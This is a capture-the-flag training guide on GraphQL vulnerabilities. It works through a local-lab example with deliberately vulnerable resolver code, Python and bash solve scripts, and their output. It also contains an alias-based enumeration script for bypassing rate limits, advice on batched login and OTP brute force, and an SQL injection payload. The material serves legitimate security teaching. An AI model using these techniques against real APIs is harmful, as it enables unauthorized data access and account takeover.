# GraphQL Vulnerabilities

> **Category:** Web · Advanced · **Difficulty:** Intermediate · **Lab demo:** `solves/s35_graphql.py` (verified ✔, graphene)
> **Related:** [05 API discovery](../../challenge-types/api-discovery/README.md) · [26 IDOR](../../challenge-types/idor/README.md) · [38 API authorization](../../challenge-types/api-authorization-flaws/README.md)
> **Practice first:** exercise W35 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** GraphQL exposes one endpoint (`/graphql`) where clients ask for exactly the fields they want. Common bugs: **introspection** reveals the whole schema (hidden fields, admin mutations); resolvers skip **authorization**; queries can be batched or aliased to bypass rate limits; arguments are injectable.
- **Objective:** Discover hidden fields and operations, then read or modify data you shouldn't (often an IDOR through `user(id:)`).
- **Concepts:** Schema, types, queries, mutations, introspection, resolvers, aliases, batching.
- **Why organisers use it:** It's a modern API style with its own recon process.
- **Difficulty:** Intermediate.

## Recognition
- **Endpoints:** `/graphql`, `/api/graphql`, `/graphiql`, `/v1/graphql`, `/playground`, `/altair`.
- **Requests:** `POST` with JSON `{"query":"{ me { id } }", "variables":{…}}`; responses `{"data":{…}}` or `{"errors":[…]}`.
- **Error messages:** `Cannot query field "x" on type "User". Did you mean "y"?`: field suggestions leak names even when introspection is off.

## Prerequisites
- **Essential**
  - **Introspection:** `__schema` and `__type` queries return every type, field, argument and mutation.
  - **Resolvers:** functions that fetch each field. Authorization must be checked *in each one*; forgetting a single resolver exposes data.
  - Query syntax: `query($id:Int!){ user(id:$id){ id username } }`; mutations change data.
- **Helpful:** Aliases (`a:user(id:1){…} b:user(id:2){…}`) let you make many calls in one request; batching (an array of queries); field suggestions; the `node(id:)` global ID pattern (base64 `Type:id`).
- **Advanced:** SQL/NoSQL injection inside arguments; DoS via deep nesting (avoid on shared infrastructure); CSRF on GraphQL over GET or form-encoded POST.

## Tools
| Tool | Use | Note |
|---|---|---|
| curl / requests | Send queries | `curl -s -X POST -H 'Content-Type: application/json' -d '{"query":"{__schema{types{name}}}"}' http://t/graphql` |
| GraphQL Voyager | Visualise the introspection result | paste the JSON |
| InQL (Burp extension) | Schema → ready-made queries | — |
| clairvoyance | Rebuild the schema from suggestions when introspection is disabled | `clairvoyance http://t/graphql -o schema.json` |
| Altair / GraphiQL | Interactive client | — |

### Scripts and automation
- **Compact introspection query:**
  ```graphql
  { __schema { queryType{name} mutationType{name}
      types { name kind fields { name args { name type { name kind ofType { name } } } type { name kind ofType { name } } } } } }
  ```
  Save the output as `schema.json` and load it in GraphQL Voyager.
- **Alias-based enumeration** (many IDs in one request; bypasses per-request rate limits):
  ```python
  q = "{" + " ".join(f"u{i}:user(id:{i}){{id username internalNote}}" for i in range(1, 51)) + "}"
  print(requests.post(URL, json={"query": q}).json())
  ```

## Solving workflow
1. **Locate the endpoint** (paths in B, JS bundles, network tab).
2. **Send the full introspection query** (or at least `__schema{queryType{fields{name args{name}}} mutationType{fields{name}}}`).
3. **List the interesting items:** fields named `password`, `secret`, `note`, `internal`, `flag`, `token`, `isAdmin`; queries taking `id` arguments; mutations like `updateRole`, `deleteUser`, `createAdmin`.
4. **Ask for hidden fields** on the objects you already can access (`me { … internalNote }`).
5. **Test object authorization:** query `user(id: 1)` and other IDs ([26](../../challenge-types/idor/README.md)).
6. **Test mutations** for missing authorization and mass-assignment inputs.
7. **Introspection disabled?** Use error suggestions / clairvoyance, and JS bundles (front-end queries list fields).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Our new GraphQL API only gives you your own profile."* Target: `POST http://localhost:5000/graphql`.

**Vulnerable code** (introspection on; `user(id:)` has no ownership check; internal field exposed):
<!-- BEGIN lab-source routes/advanced.py:Query -->
_Vulnerable code: `challenges/web/scripts/lab/routes/advanced.py`_

```python
class Query(graphene.ObjectType):
    me = graphene.Field(User)
    user = graphene.Field(User, id=graphene.Int(required=True))

    def resolve_me(self, info):
        return User(**USERS35[1])

    def resolve_user(self, info, id):        # no authorization on arbitrary id
        for u in USERS35:
            if u["id"] == id:
                return User(**u)
        return None
```
<!-- END lab-source routes/advanced.py:Query -->

**Solve script:**
<!-- BEGIN demo-code s35 -->
_File: `challenges/web/scripts/lab/solves/s35_graphql.py`_

```python
"""35 GraphQL: introspection lists every type and field, including ones the UI never uses."""
import json
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/graphql"


def gql(q, v=None):
    return requests.post(URL, json={"query": q, "variables": v}).json()


step("What the front-end asks for")
show("me", gql("{ me { id username } }"))

step("Introspection: list query fields and their arguments")
q = "{ __schema { queryType { fields { name args { name type { name kind ofType { name } } } } } } }"
show("query fields", json.dumps(gql(q)["data"]["__schema"]["queryType"]["fields"]))
step("Fields of the User type")
q = '{ __type(name: "User") { fields { name type { name } } } }'
show("User fields", json.dumps(gql(q)["data"]))

step("user(id:) takes any id and internalNote is exposed. Ask for admin (id 1)")
res = gql("query($id:Int!){ user(id:$id){ id username internalNote } }", {"id": 1})
show("user 1", res)
done(find_flag(json.dumps(res)))
```
<!-- END demo-code s35 -->

**Actual output:**
<!-- BEGIN demo-output s35 -->
```text
$ python3 solves/s35_graphql.py
[*] What the front-end asks for
    me: {'data': {'me': {'id': 2, 'username': 'alice'}}}
[*] Introspection: list query fields and their arguments
    query fields: [{"args": [], "name": "me"}, {"args": [{"name": "id", "type": {"kind": "NON_NULL", "name": null, "ofType": {"name": "Int"}}}], "name": "user"}]
[*] Fields of the User type
    User fields: {"__type": {"fields": [{"name": "id", "type": {"name": "Int"}}, {"name": "username", "type": {"name": "String"}}, {"name": "internalNote", "type": {"name": "String"}}]}}
[*] user(id:) takes any id and internalNote is exposed. Ask for admin (id 1)
    user 1: {'data': {'user': {'id': 1, 'internalNote': 'FLAG{introspection_reveals_hidden_fields}', 'username': 'admin'}}}
[+] FLAG: FLAG{introspection_reveals_hidden_fields}
```
<!-- END demo-output s35 -->

**Interpretation:** The front-end only asks `me { id username }`. Introspection lists a second query, `user(id: Int!)`, and a `User` field `internalNote` the UI never shows. Combining them, `user(id: 1) { internalNote }` returns the admin's note: an IDOR plus excessive data exposure, both found purely from the schema.

**Why it works:** GraphQL makes *every* field and resolver part of the public surface. Without per-resolver authorization, any client can ask for anything the schema defines. Fixes: authorization in resolvers (or field-level directives), disable introspection in production, and don't expose internal fields.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s35 -->
_File: `challenges/web/scripts/lab/solves/s35_graphql.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 35 GraphQL from a Kali terminal: introspection with curl + jq, then query the hidden field for another user.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/graphql
q() { jq -n --arg q "$1" '{query:$q}' | curl -s -H 'Content-Type: application/json' -d @- $U; }
q '{ me { id username } }'; echo
q '{ __schema { queryType { fields { name args { name } } } } }' | jq -c '.data.__schema.queryType.fields'
q '{ __type(name: "User") { fields { name } } }' | jq -c '[.data.__type.fields[].name]'
q '{ user(id: 1) { id username internalNote } }' | tee /tmp/wk/w35; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w35 | head -1)"
```
<!-- END demo-kali s35 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s35 -->
```text
$ bash solves/s35_graphql.sh
{"data":{"me":{"id":2,"username":"alice"}}}

[{"args":[],"name":"me"},{"args":[{"name":"id"}],"name":"user"}]
["id","username","internalNote"]
{"data":{"user":{"id":1,"internalNote":"FLAG{introspection_reveals_hidden_fields}","username":"admin"}}}

[+] FLAG: FLAG{introspection_reveals_hidden_fields}
```
<!-- END demo-kali-output s35 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Forgetting `Content-Type: application/json`:** many servers reject the body otherwise.
- **Non-null arguments:** `Int!` requires a value. Use variables to avoid quoting problems.
- **Introspection disabled → giving up:** suggestions still leak field names (`Did you mean…`).
- **Huge nested queries on shared infra:** they can DoS the challenge. Avoid.
- **Dead end:** resolvers check ownership and fields are minimal. Look at mutations and the auth flow.

### Advanced techniques and variations
- **Batching brute force:** send 1,000 login mutations or OTP checks in one HTTP request (aliases or arrays).
- **Injection in arguments:** `user(name: "x' OR 1=1-- -")` when the resolver builds SQL.
- **`node(id:)`** with base64 global IDs: decode `VXNlcjox` = `User:1`, then iterate.
- **GET-based GraphQL** enables CSRF on mutations ([14](../../challenge-types/cross-site-request-forgery/README.md)).

## Quick reference
| | |
|---|---|
| **Recognise** | `/graphql`, `{"query":…}`, `{"data":…}` |
| **First 3 actions** | introspection · list sensitive fields/queries/mutations · query hidden fields + other IDs |
| **Tools** | curl/requests, GraphQL Voyager, InQL, clairvoyance |
| **Key queries** | `{__schema{queryType{fields{name args{name}}}}}` · `{__type(name:"User"){fields{name}}}` · aliases for enumeration |
| **Next steps** | IDOR → [26](../../challenge-types/idor/README.md) · mutations → [38](../../challenge-types/api-authorization-flaws/README.md) |
| **Pitfalls** | content type, non-null args, giving up when introspection is off |
